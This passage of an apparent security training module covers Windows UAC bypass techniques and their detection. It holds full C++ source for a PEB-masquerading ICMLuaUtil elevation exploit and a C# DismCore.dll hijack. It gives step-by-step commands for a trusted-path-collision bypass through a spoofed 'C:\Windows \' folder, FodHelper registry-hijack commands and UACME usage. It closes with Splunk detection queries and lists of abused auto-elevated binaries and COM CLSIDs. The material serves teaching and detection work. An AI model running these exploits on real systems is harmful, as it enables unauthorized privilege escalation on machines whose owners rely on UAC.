    bo.dwClassContext = CLSCTX_LOCAL_SERVER;

    return CoGetObject(szMoniker, &bo, riid, ppv);
}

extern "C" __declspec(dllexport) int WINAPI COMRun(void)
{
    HRESULT hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    if (FAILED(hr) && hr != RPC_E_CHANGED_MODE)
        return 1;

    ICMLuaUtil* pElevated = nullptr;

    hr = CoCreateInstanceAsAdmin(NULL, CLSID_CMSTPLUA, IID_ICMLuaUtil, (void**)&pElevated);
    if (FAILED(hr) || !pElevated) {
        CoUninitialize();
        return 1;
    }

    hr = pElevated->lpVtbl->ShellExec(
        pElevated,
        L"C:\\Windows\\System32\\cmd.exe",
        nullptr,
        nullptr,
        0,
        SW_SHOW
    );

    pElevated->lpVtbl->Release(pElevated);
    CoUninitialize();

    return SUCCEEDED(hr) ? 0 : 1;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved)
{
    UNREFERENCED_PARAMETER(hModule);
    UNREFERENCED_PARAMETER(lpReserved);
    return TRUE;
}
```
</details>

<details>
<summary>Click here to display the complete C++ source of <code>PebComAbuse.exe</code></summary>

```cpp
#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0601
#include <Windows.h>
#include <winternl.h>
#include <objbase.h>
#include <strsafe.h>
#include <iostream>
#pragma comment(lib, "ole32.lib")

typedef struct _UNICODE_STRING_T {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} UNICODE_STRING_T;

typedef struct _LDR_DATA_TABLE_ENTRY_T {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING_T FullDllName;
    UNICODE_STRING_T BaseDllName;
} LDR_DATA_TABLE_ENTRY_T, *PLDR_DATA_TABLE_ENTRY_T;

typedef struct _PEB_LDR_DATA_T {
    ULONG Length;
    BOOLEAN Initialized;
    PVOID SsHandle;
    LIST_ENTRY InLoadOrderModuleList;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
} PEB_LDR_DATA_T, *PPEB_LDR_DATA_T;

typedef struct _PEB_T {
    BYTE Reserved1[0x18];
    PPEB_LDR_DATA_T Ldr;
} PEB_T, *PPEB_T;

#ifdef _M_X64
PPEB_T GetPeb()
{
    return (PPEB_T)__readgsqword(0x60);
}
#else
#error This PoC is intended for x64 builds only.
#endif

struct ICMLuaUtil;
struct ICMLuaUtilVtbl {
    HRESULT (STDMETHODCALLTYPE* QueryInterface)(ICMLuaUtil* This, REFIID riid, void** ppvObject);
    ULONG (STDMETHODCALLTYPE* AddRef)(ICMLuaUtil* This);
    ULONG (STDMETHODCALLTYPE* Release)(ICMLuaUtil* This);
    HRESULT (STDMETHODCALLTYPE* Method1)(ICMLuaUtil* This);
    HRESULT (STDMETHODCALLTYPE* Method2)(ICMLuaUtil* This);
    HRESULT (STDMETHODCALLTYPE* Method3)(ICMLuaUtil* This);
    HRESULT (STDMETHODCALLTYPE* Method4)(ICMLuaUtil* This);
    HRESULT (STDMETHODCALLTYPE* Method5)(ICMLuaUtil* This);
    HRESULT (STDMETHODCALLTYPE* Method6)(ICMLuaUtil* This);
    HRESULT (STDMETHODCALLTYPE* ShellExec)(
        ICMLuaUtil* This,
        LPCWSTR lpFile,
        LPCWSTR lpParameters,
        LPCWSTR lpDirectory,
        ULONG fMask,
        ULONG nShow
    );
};

struct ICMLuaUtil {
    const ICMLuaUtilVtbl* lpVtbl;
};

const CLSID CLSID_CMSTPLUA = { 0x3E5FC7F9, 0x9A51, 0x4367, { 0x90, 0x63, 0xA1, 0x20, 0x24, 0x4F, 0xBE, 0xC7 } };
const IID IID_ICMLuaUtil = { 0x6EDD6D74, 0xC007, 0x4E75, { 0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C } };

bool MasqueradeAsExplorer()
{
    PPEB_T peb = GetPeb();
    if (!peb || !peb->Ldr)
        return false;

    PEB_LDR_DATA_T* Ldr = peb->Ldr;
    LIST_ENTRY* head = &Ldr->InLoadOrderModuleList;
    LIST_ENTRY* curr = head->Flink;

    WCHAR selfPath[MAX_PATH];
    if (!GetModuleFileNameW(NULL, selfPath, MAX_PATH))
        return false;

    const WCHAR* fakeFullPath = L"C:\\Windows\\explorer.exe";
    const WCHAR* fakeBaseName = L"explorer.exe";

    while (curr != head)
    {
        PLDR_DATA_TABLE_ENTRY_T entry =
            CONTAINING_RECORD(curr, LDR_DATA_TABLE_ENTRY_T, InLoadOrderLinks);

        if (entry->FullDllName.Buffer)
        {
            if (_wcsicmp(selfPath, entry->FullDllName.Buffer) == 0)
            {
                size_t fullLenBytes = wcslen(fakeFullPath) * sizeof(WCHAR);
                if (fullLenBytes <= entry->FullDllName.MaximumLength)
                {
                    memcpy(entry->FullDllName.Buffer, fakeFullPath, fullLenBytes + sizeof(WCHAR));
                    entry->FullDllName.Length = static_cast<USHORT>(fullLenBytes);
                }

                if (entry->BaseDllName.Buffer)
                {
                    size_t baseLenBytes = wcslen(fakeBaseName) * sizeof(WCHAR);
                    if (baseLenBytes <= entry->BaseDllName.MaximumLength)
                    {
                        memcpy(entry->BaseDllName.Buffer, fakeBaseName, baseLenBytes + sizeof(WCHAR));
                        entry->BaseDllName.Length = static_cast<USHORT>(baseLenBytes);
                    }
                }
                return true;
            }
        }
        curr = curr->Flink;
    }
    return false;
}

HRESULT CoCreateInstanceAsAdmin(HWND hwnd, REFCLSID rclsid, REFIID riid, void** ppv)
{
    WCHAR szCLSID[64] = { 0 };
    WCHAR szMoniker[256] = { 0 };

    if (StringFromGUID2(rclsid, szCLSID, ARRAYSIZE(szCLSID)) == 0)
        return E_FAIL;

    HRESULT hr = StringCchPrintfW(
        szMoniker,
        ARRAYSIZE(szMoniker),
        L"Elevation:Administrator!new:%s",
        szCLSID
    );
    if (FAILED(hr))
        return hr;

    BIND_OPTS3 bo;
    ZeroMemory(&bo, sizeof(bo));
    bo.cbStruct = sizeof(bo);
    bo.hwnd = hwnd;
    bo.dwClassContext = CLSCTX_LOCAL_SERVER;

    return CoGetObject(szMoniker, &bo, riid, ppv);
}

int wmain()
{
    std::wcout << L"[+] ICMLuaUtil PEB Masquerading PoC\n";

    if (!MasqueradeAsExplorer())
    {
        std::wcout << L"[-] Failed to masquerade PEB as explorer.exe\n";
        return 1;
    }

    std::wcout << L"[+] PEB masquerading done (pretending to be explorer.exe)\n";

    HRESULT hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    if (FAILED(hr) && hr != RPC_E_CHANGED_MODE)
    {
        std::wcout << L"[-] CoInitializeEx failed: 0x" << std::hex << hr << L"\n";
        return 1;
    }

    ICMLuaUtil* pElevated = nullptr;
    hr = CoCreateInstanceAsAdmin(NULL, CLSID_CMSTPLUA, IID_ICMLuaUtil, (void**)&pElevated);
    if (FAILED(hr) || !pElevated)
    {
        std::wcout << L"[-] CoCreateInstanceAsAdmin failed: 0x" << std::hex << hr << L"\n";
        CoUninitialize();
        return 1;
    }

    std::wcout << L"[+] Got elevated ICMLuaUtil instance\n";

    hr = pElevated->lpVtbl->ShellExec(
        pElevated,
        L"C:\\Windows\\System32\\cmd.exe",
        nullptr,
        nullptr,
        0,
        SW_SHOW
    );

    if (FAILED(hr))
    {
        std::wcout << L"[-] ShellExec failed: 0x" << std::hex << hr << L"\n";
    }
    else
    {
        std::wcout << L"[+] ShellExec success, elevated cmd.exe should be running\n";
    }

    pElevated->lpVtbl->Release(pElevated);
    CoUninitialize();
    return 0;
}
```

</details>
<br>


# Pkgmgr DISM UAC bypass Analysis - T1574.001
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **package.xml**: `C:\Users\kevin\Desktop\package.xml`
- **ProcMon64.exe**: `C:\Users\kevin\Desktop\ProcMon64.exe`
- **ApiMonitor.exe**: `C:\Users\Administrator\Desktop\API Monitor\apimonitor-x64.exe`
- **Dism.exe (Copy)**: `C:\Users\kevin\Desktop\dism\Dism.exe`
- **DllHijack.dll**: `C:\Users\Kevin\Desktop\DllHijack\DllHijack.dll`
- **test_string.exe**: `C:\Users\kevin\Desktop\test_string.exe`

---

Besides the `autoElevate` setting in the manifest, an executable can also be auto-elevated if it appears in `AutoApproveEXEList`.

```text
cttunesvr.exe
inetmgr.exe
migsetup.exe
mmc.exe
oobe.exe
pkgmgr.exe
provisionshare.exe
provisionstorage.exe
spinstall.exe
winsat.exe
<...>
```

`pkgmgr.exe` (Windows Package Manager) is part of this list, it is a Windows Package Manager tool used to manage Windows packages, components, features, and drivers.

![Windows Package Manager help dialog stating PkgMgr.exe is deprecated and advising use of DISM.exe; lists common command‑line options (install/uninstall updates/packages, offline image paths, unattended file, quiet/restart, log file).](images/module-334-027.png)<br>

Even though `pkgmgr.exe` is deprecated in favor of `dism.exe`, it still exists and runs in High Integrity mode, even on latest Windows versions (i.e. Windows 11 25H2):

![Process list showing PkgMgr.exe running under cmd.exe/conhost.exe at Medium integrity, while SystemSettingsAdminFlow.exe runs at High integrity.](images/module-334-026.png)<br>

`pkgmgr.exe` supports unattended package installation via the `/n` argument, which points to an XML file describing the package’s `assemblyIdentity` and location. The following XML file (`package.xml`) is an unattended servicing instruction that tells Windows to install a specific update package during setup by pointing to the CAB file containing the update,

```xml
<?xml version="1.0" encoding="utf-8"?>
<unattend xmlns="urn:schemas-microsoft-com:unattend">
  <servicing>
    <package action="install">
      <assemblyIdentity name="Package" version="2.0.1.1" language="neutral"
                        processorArchitecture="x86" publicKeyToken="31bf3856ad364e35"/>
      <source location="%configsetroot%\Windows6.0-KB929761-x86.CAB" />
    </package>
  </servicing>
</unattend>
```

First run the following command for:

```shell
C:\Users\kevin>pkgmgr.exe /n:C:\Users\kevin\Desktop\package.xml
```

After the above command is run, `pkgmgr.exe` shows an error stating that _"The system cannot find the file specified"_. To process unattended files, `pkgmgr.exe` spawns `dism.exe` with `/apply-unattend`.  This can be seen on `ProcMon64.exe` via the "Process Tree" view on ProcMon:

![Process tree shows cmd.exe launching PkgMgr.exe, then dism.exe (PID 1764) running dism.exe /online /norestart /apply-unattend:"C:\Users\Kevin\Desktop\package.xml" as user DESKTOP-ALFBT6F\Kevin.](images/module-334-033.png)<br>
Using ProcMon to monitor `dism.exe`, we see it attempts to load `DismCore.dll`. It first looks inside its application directory (`C:\Windows\system32\`) and fails with `NAME NOT FOUND`, then successfully finds the DLL under the `Dism` directory.

![Procmon shows dism.exe (PID 1764) loading C:\Windows\System32\Dism\DismCore.dll; one lookup for C:\Windows\System32\DismCore.dll returns NAME NOT FOUND, others succeed.](images/module-334-032.png)<br>
When an application attempts to load a dynamic library without specifying a full path, Windows resolves the DLL by following a defined search order. In this case, `Dism.exe` first looks for `DismCore.dll` in the `<Application Directory>`, then in `<Application Directory>\<Application Name>`. If an adversary places a malicious DLL in the `Dism.exe` directory, it will be resolved and loaded before the legitimate DLL.

To inspect how `dism.exe` loads `DismCore.dll`, we can use ApiMonitor tool. Configure the API filter under `System Services -> Dynamic‑Link Libraries -> Kernel32.dll` and select all functions.

![API Monitor filter tree under Dynamic‑Link Libraries → Kernel32.dll listing Windows API functions, with LoadLibraryA selected (highlighted).](images/module-334-031.png)<br>

After that, click the _"Monitor New Process"_ button on ApiMonitor, then select the copied `Dism.exe` in the Monitor Process window:

![API Monitor “Monitor Process” dialog set to run C:\Users\Kevin\Desktop\dism\Dism.exe (start folder C:\Users\Kevin\Desktop\dism), with process info showing 64‑bit and not elevated.](images/module-334-030.png)<br>

After execution, ApiMonitor shows failed `LoadLibraryExW` calls for `DismCore.dll`. `dism.exe` searches its folder and then the `Dism` subfolder, matching the ProcMon results.

![API Monitor log for Dism.exe highlighting failed DLL loads: LoadLibraryExW("C:\Users\Kevin\Desktop\dism\DismCore.dll") returns NULL with Error 126 (“The specified module could not be found”) on two calls.](images/module-334-029.png)<br>

If we place our own `DismCore.dll` alongside `dism.exe` and rerun ApiMonitor, we see that `DismCore.dll` loads successfully via `LoadLibraryExW`. `dism.exe` then attempts to retrieve `DllGetClassObject` using `GetProcAddress`.

![API Monitor log for Dism.exe showing successful loading of C:\Users\Kevin\Desktop\dism\DismCore.dll via LoadLibraryExW, then calling GetProcAddress for DllGetClassObject (returns a non‑null address).](images/module-334-028.png)<br>

The following DLL (exporting `DllGetClassObject` and spawning `cmd.exe`) written C# can be compiled and placed as `DismCore.dll` to hijack execution:

```csharp
using RGiesecke.DllExport;
using System.Runtime.InteropServices;
using System.Diagnostics;

namespace DllHijack
{
    public class DllHijack
    {
        [DllExport("DllGetClassObject", CallingConvention = CallingConvention.StdCall)]
        public static bool DllGetClassObject()
        {
            Process.Start("C:\\Windows\\system32\\cmd.exe");
            return false;
        }
    }
}
```

We can combine a **`Dism.exe`** DLL hijacking attack with **`PkgMgr`** to execute arbitrary code at a High Integrity Level, since all child processes spawned by an elevated **`PkgMgr`** instance inherit the same elevated integrity level. To successfully hijack a DLL located in a Windows system directory, an adversary must also bypass UAC, which protects Windows system folders from unauthorized file write operations. In earlier versions of Windows, this could be achieved by abusing the auto-elevated **`IFileOperation`** COM interface to copy malicious files. This behavior was later fixed by enforcing an elevation prompt whenever **`IFileOperation`** attempts to copy files into a Windows directory.
 (Cf. `CCopyTree::PromptDangerousOperation` in `windows.storage.dll`):

```cpp
__int64 __fastcall CCopyTree::PromptDangerousOperation(__int64 a1, HWND a2, HDPA *a3, char a4, char a5)
{
// <SNIP>

   if ( v15 > 0 )
    {
      while ( 1 )
      {
        Ptr = (CPendingOperation *)DPA_GetPtr(*a3, v16);
        if ( Ptr )
        {
          v34[0] = 0;
          CPendingOperation::IsDestinationWinDir(Ptr, v34);
          if ( v34[0] )
            break;
        }
        if ( ++v16 >= v15 )
          goto LABEL_23;
      }
      v7 = 1;
    }

// <SNIP>
```

UAC can still be bypassed by chaining auto‑elevated binaries or COM classes to place a malicious DLL in a protected directory. Another technique is the **trusted path collision attack**, which abuses [directory name normalization](https://learn.microsoft.com/en-us/dotnet/standard/io/file-path-formats).

Examining ACLs for `C:\Windows`, Users have only read/execute permissions:

![Advanced Security Settings for C:\Windows showing permissions; highlighted entry grants Users Read & execute access applying to this folder, subfolders, and files (owner: TrustedInstaller).](images/module-334-035.png)<br>

But on the root `C:\` drive, Users can create folders and write data:

![Advanced Security Settings for Local Disk (C:) showing NTFS permissions; highlighted entries grant Users (WS-1\Users) Create folders/append data on this folder and subfolders and Create files/write data on subfolders only (owner: TrustedInstaller).](images/module-334-034.png)<br>

We can verify this by creating a test folder in `C:\`:

```shell
C:\>whoami
corp\kevin

C:\>mkdir test

C:\>dir
 Volume in drive C has no label.
 Volume Serial Number is 1CE9-1AB3

 Directory of C:\

05/08/2021  12:20 AM    <DIR>          PerfLogs
11/26/2025  10:03 AM    <DIR>          Program Files
11/22/2023  12:54 PM    <DIR>          Program Files (x86)
12/15/2025  02:10 PM    <DIR>          test
12/05/2025  11:31 AM    <DIR>          Tools
12/12/2025  12:28 PM    <DIR>          Users
11/26/2025  10:07 AM    <DIR>          Windows
               0 File(s)              0 bytes
               7 Dir(s)  28,505,522,176 bytes fre
```

We can even create a second Windows folder by appending a space:

```shell
C:\>mkdir "C:\Windows \"

C:\>dir
 Volume in drive C has no label.
 Volume Serial Number is 1CE9-1AB3

 Directory of C:\

05/08/2021  12:20 AM    <DIR>          PerfLogs
11/26/2025  10:03 AM    <DIR>          Program Files
11/22/2023  12:54 PM    <DIR>          Program Files (x86)
12/05/2025  11:31 AM    <DIR>          Tools
12/12/2025  12:28 PM    <DIR>          Users
11/26/2025  10:07 AM    <DIR>          Windows
12/15/2025  02:13 PM    <DIR>          Windows
               0 File(s)              0 bytes
               7 Dir(s)  28,505,518,080 bytes free

```

`Get-Acl` confirms that `C:\Windows \` is indeed writable by a regular user:

```powershell
PS C:\Users\kevin> Get-Acl C:\Windows | Format-List

Path   : Microsoft.PowerShell.Core\FileSystem::C:\Windows
Owner  : NT SERVICE\TrustedInstaller
Group  : NT SERVICE\TrustedInstaller
Access : CREATOR OWNER Allow  268435456
         NT AUTHORITY\SYSTEM Allow  268435456
         NT AUTHORITY\SYSTEM Allow  Modify, Synchronize
         BUILTIN\Administrators Allow  268435456
         BUILTIN\Administrators Allow  Modify, Synchronize
         BUILTIN\Users Allow  -1610612736
         BUILTIN\Users Allow  ReadAndExecute, Synchronize
         NT SERVICE\TrustedInstaller Allow  268435456
         NT SERVICE\TrustedInstaller Allow  FullControl
         APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES Allow  ReadAndExecute, Synchronize
         APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES Allow  -1610612736
         APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES Allow  ReadAndExecute, Synchronize
         APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES Allow  -1610612736
Audit  :
Sddl   : O:S-1-5-80-956008885-3418522649-1831038044-1853292631-2271478464G:S-1-5-80-956008885-3418522649-1831038044-185
         3292631-2271478464D:PAI(A;OICIIO;GA;;;CO)(A;OICIIO;GA;;;SY)(A;;0x1301bf;;;SY)(A;OICIIO;GA;;;BA)(A;;0x1301bf;;;
         BA)(A;OICIIO;GXGR;;;BU)(A;;0x1200a9;;;BU)(A;CIIO;GA;;;S-1-5-80-956008885-3418522649-1831038044-1853292631-2271
         478464)(A;;FA;;;S-1-5-80-956008885-3418522649-1831038044-1853292631-2271478464)(A;;0x1200a9;;;AC)(A;OICIIO;GXG
         R;;;AC)(A;;0x1200a9;;;S-1-15-2-2)(A;OICIIO;GXGR;;;S-1-15-2-2)



PS C:\Users\kevin> Get-Acl "C:\Windows \" | Format-List

Path   : Microsoft.PowerShell.Core\FileSystem::C:\Windows \
Owner  : CORP\kevin
Group  : CORP\Domain Users
Access : NT AUTHORITY\SYSTEM Allow  FullControl
         BUILTIN\Administrators Allow  FullControl
         BUILTIN\Users Allow  ReadAndExecute, Synchronize
         BUILTIN\Users Allow  AppendData
         BUILTIN\Users Allow  CreateFiles
         CORP\kevin Allow  FullControl
         CREATOR OWNER Allow  268435456
Audit  :
Sddl   : O:S-1-5-21-1635562852-2158749973-1976742013-4603G:DUD:AI(A;OICIID;FA;;;SY)(A;OICIID;FA;;;BA)(A;OICIID;0x1200a9
         ;;;BU)(A;CIID;LC;;;BU)(A;CIID;DC;;;BU)(A;ID;FA;;;S-1-5-21-1635562852-2158749973-1976742013-4603)(A;OICIIOID;GA
         ;;;CO)        
```

The main idea behind a trusted path collision attack relies on the **`GetLongPathNameW`** WINAPI call, which is used by the AppInfo service to normalize executable file paths. A call to **`GetLongPathNameW`** produces the same result for both `C:\Windows\System32\dism.exe` and `C:\Windows \System32\dism.exe`, as it removes the trailing space in the `Windows ` directory name. `test_string.exe` computes the long path for both of the two paths using `GetLongPathNameW`, its source code is provided at the end of this section. As we can observe, `GetLongPathNameW` effectively removes the trailing space and returns the same normalized path string for both paths:

```shell
C:\Users\kevin\Desktop>test_string.exe
[Path1]: C:\Windows \System32\dism.exe
[Path1] After GetLongPathNameW: C:\Windows \System32\dism.exe

[Path2]: C:\Windows\System32\dism.exe
[Path2] After GetLongPathNameW: C:\Windows\System32\Dism.exe
```

Thus, to abuse this, we create a rogue `system32` folder under the forged `Windows` directory and place a benign `pkgmgr.exe`, a benign `dism.exe`, and the malicious `dismcore.dll`:

```shell
C:\Users\kevin\Desktop>mkdir "C:\Windows "

C:\Users\kevin\Desktop>mkdir "\??\C:\Windows \system32"

C:\Users\kevin\Desktop>copy C:\Windows\system32\pkgmgr.exe "\??\C:\Windows \system32\
        1 file(s) copied.

C:\Users\kevin\Desktop>copy C:\Windows\system32\dism.exe "\??\C:\Windows \system32\"
        1 file(s) copied.

C:\>copy C:\Users\Kevin\Desktop\DllHijack\DllHijack.dll "\??\C:\Windows \system32\DismCore.dll"
        1 file(s) copied.
```

Then, to bypass UAC, we simply execute `pkgmgr.exe` from the rogue Windows directory using the `/n` argument, which launches `dism.exe` that loads our malicious `dismcore.dll` which provokes the spawn of an elevated `cmd.exe` process:

```shell
C:\>"C:\Windows \system32\pkgmgr.exe" /n:test
```

```shell
C:\Windows\system32>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== ========
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Disabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Disabled
SeSecurityPrivilege                       Manage auditing and security log                                   Disabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Disabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Disabled
SeSystemProfilePrivilege                  Profile system performance                                         Disabled
SeSystemtimePrivilege                     Change the system time                                             Disabled
SeProfileSingleProcessPrivilege           Profile single process                                             Disabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Disabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Disabled
SeBackupPrivilege                         Back up files and directories                                      Disabled
<SNIP>
```


---
### Sources

<details>
<summary>Click here to display the C++ source of <code>test_string.exe</code></summary>


```cpp
#include <windows.h>
#include <iostream>
#include <string>

std::wstring GetLongPath(const std::wstring& path) {
    DWORD bufferSize = GetLongPathNameW(path.c_str(), nullptr, 0);

    if (bufferSize == 0) {
        return path;
    }

    std::wstring longPath;
    longPath.resize(bufferSize);

    DWORD result = GetLongPathNameW(path.c_str(), &longPath[0], bufferSize);

    if (result == 0) {
        return path;
    }

    longPath.resize(result);

    return longPath;
}

int main() {
    std::wstring path1 = L"C:\\Windows \\System32\\dism.exe";
    std::wstring path2 = L"C:\\Windows\\System32\\dism.exe";

    std::wcout << L"[Path1]: " << path1 << std::endl;
    std::wstring longPath1 = GetLongPath(path1);
    std::wcout << L"[Path1] After GetLongPathNameW: " << longPath1 << std::endl;

    std::wcout << std::endl;

    std::wcout << L"[Path2]: " << path2 << std::endl;
    std::wstring longPath2 = GetLongPath(path2);
    std::wcout << L"[Path2] After GetLongPathNameW: " << longPath2 << std::endl;

    return 0;
}
```


# UAC Bypass Techniques - Detections

---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Make sure you have completed the previous section and spawned the target system from there.  
            Once the target is running, RDP into the Target IP using the provided credentials.  
            Most of the actions and commands covered from this point to the end of this section can be reproduced directly on the target system, allowing for a more complete understanding of the topics discussed.
        </p>
    </div>
</div>

<u>Within the test VM, the compiled sample program and tools can be found at the following paths:</u>

* **splunk.exe**: `C:\Program Files\Splunk\bin\splunk.exe`
* **Akagi64.exe**: `C:\Users\kevin\Desktop\UACME\Akagi64.exe`
---

Based on the analysis of UAC internals and bypass techniques, multiple Splunk detection rules can be developed to target different attack stages and areas. Testing and initial baselining for detection can be performed using the [UACME](https://github.com/hfiref0x/UACME) project, which is a collection of various UAC bypass techniques implemented in C++.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code>.
</p>
    </div>
</div>

### Medium Integrity Process Launches High Integrity Process

The following Splunk query detects cases where a high integrity process is launched by a medium integrity process, which is typical of auto-elevated executable hijacking. To correctly correlate integrity levels between parent and child processes, this rule requires unique process identifiers, such as `process_guid`, because `process_id` values can be reused. 

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
| table _time host user process process_id process_guid parent_process_name ParentCommandLine parent_process_id parent_process_guid process_integrity_level
| join type=left parent_process_guid [
    search index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
    | table process_guid process_id process_name process_integrity_level
    | rename process_guid as parent_process_guid process_name as parent_process_name process_integrity_level as parent_process_integrity_level
]
| search process_integrity_level!=Medium AND parent_process_integrity_level=Medium
```

![Splunk “New Search” running a Sysmon EventCode=1 query that joins parent/child processes and filters for parent integrity = Medium but child integrity ≠ Medium; results show 2 events on WS‑1 (user Wade.Murphy) where vc_redist.x64.exe and fodhelper.exe run at High integrity from Medium‑integrity parents (including cmd.exe).](images/module-334-036.png)<br>

To test this detection rule, we can reproduce the same sequence of registry key additions in PowerShell to validate this detection query, just as we previously did with the FodHelper technique. 

```powershell
PS C:\> New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force

PS C:\> Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" "(default)" "C:\Windows\system32\calc.exe" -Force

PS C:\> New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force

PS C:\> Start-Process fodhelper.exe
```

### Auto-Approved Executable Child Process Execution

The following query identifies processes that are spawned by auto-elevated Windows executables that are frequently abused in UAC bypass techniques (i.e., the ones that belong to `AutoApproveEXEList`). It searches Sysmon Process Create events (`EventCode=1`) and filters on a list of known auto-elevated parent process names, such as `fodhelper.exe`, `sdclt.exe`, and `computerdefaults.exe`:


```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
parent_process_name IN ("cttunesvr.exe","inetmgr.exe","migsetup.exe","mmc.exe","oobe.exe","pkgmgr.exe","provisionshare.exe","provisionstorage.exe",
"spinstall.exe","osk.exe","fodhelper.exe","sdclt.exe","wusa.exe","dccw.exe","slui.exe","changepk.exe","computerdefaults.exe","wsreset.exe")
| table _time host user process process_id parent_process_name parent_process_id
```

![Splunk “New Search” (Sysmon EventCode=1) shows 1 process‑creation event: on host WS‑1, user Wade.Murphy ran C:\Windows\System32\calc.exe (PID 2768) with parent process fodhelper.exe (parent PID 1332) at 2024‑06‑25 13:11:42.](images/module-334-037.png)<br>

This detection rule can also be tested by configuring the registry keys as shown earlier to trigger the FodHelper UAC bypass technique.


```powershell
PS C:\> New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force

PS C:\> Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" "(default)" "C:\Windows\system32\calc.exe" -Force

PS C:\> New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force

PS C:\> Start-Process fodhelper.exe
```

### Auto-Approved COM Class Dllhost Child Process Execution

Besides auto-elevated executables, it is also possible to activate COM classes with elevated privileges. Although it can be difficult to correlate an out-of-process COM class activation back to the original process, it is still important to monitor this behavior by tracking `dllhost.exe` executions where the `/ProcessId:` argument references COM class GUIDs.

The following query looks for processes created by `dllhost.exe` when it is used to activate specific elevated COM classes. It relies on Sysmon Process Create events and checks the `ParentCommandLine` for known CLSIDs that are associated with auto-elevated COM objects.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
parent_process_name="dllhost.exe"
AND ParentCommandLine IN ("*D2E7041B-2927-42fb-8E9F-7CE93B6DC937*","*3E5FC7F9-9A51-4367-9063-A120244FBEC7*","*752438CB-E941-433F-BCB4-8B7D2329F0C8*",
"*3AD05575-8857-4850-9277-11B85BDB8E09*","*4D111E08-CBF7-4f12-A926-2C7920AF52FC*","*17CCA47D-DAE5-4E4A-AC42-CC54E28F334A*",
"*BDB57FF2-79B9-4205-9447-F5FE85F37312*","*E9495B87-D950-4AB5-87A5-FF6D70BF3E90*")
| table _time host user process process_id parent_process_name ParentCommandLine parent_process_id
```

![Splunk “New Search” (Sysmon EventCode=1) filtering for parent process dllhost.exe with specific COM /Processid GUIDs; results show 2 events on WS‑1 where user Wade.Murphy runs C:\Windows\System32\cmd.exe, spawned by dllhost.exe with command line DllHost.exe /Processid:{3E5FC7F9-9A51-4367-9063-A120244FBEC7} (PIDs 2052 and 5744).](images/module-334-038.png)<br>

To test the elevated COM interface `ICMLuaUtil`, we simply run the following command, which leverages the [UACME](https://github.com/hfiref0x/UACME) tool:

```shell
C:\Users\kevin\Desktop\UACME>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== ========
SeMachineAccountPrivilege     Add workstations to domain     Disabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled


C:\Users\kevin\Desktop\UACME>Akagi64.exe 41
```

The tool will spawn an elevated `cmd.exe` process with administrative privileges while bypassing the display of `consent.exe`.

```shell
Microsoft Windows [Version 10.0.20348.587]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== ========
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Disabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Disabled
SeSecurityPrivilege                       Manage auditing and security log                                   Disabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Disabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Disabled
SeSystemProfilePrivilege                  Profile system performance                                         Disabled
SeSystemtimePrivilege                     Change the system time                                             Disabled
SeProfileSingleProcessPrivilege           Profile single process                                             Disabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Disabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Disabled
SeBackupPrivilege                         Back up files and directories                                      Disabled
SeRestorePrivilege                        Restore files and directories                                      Disabled
SeShutdownPrivilege                       Shut down the system                                               Disabled
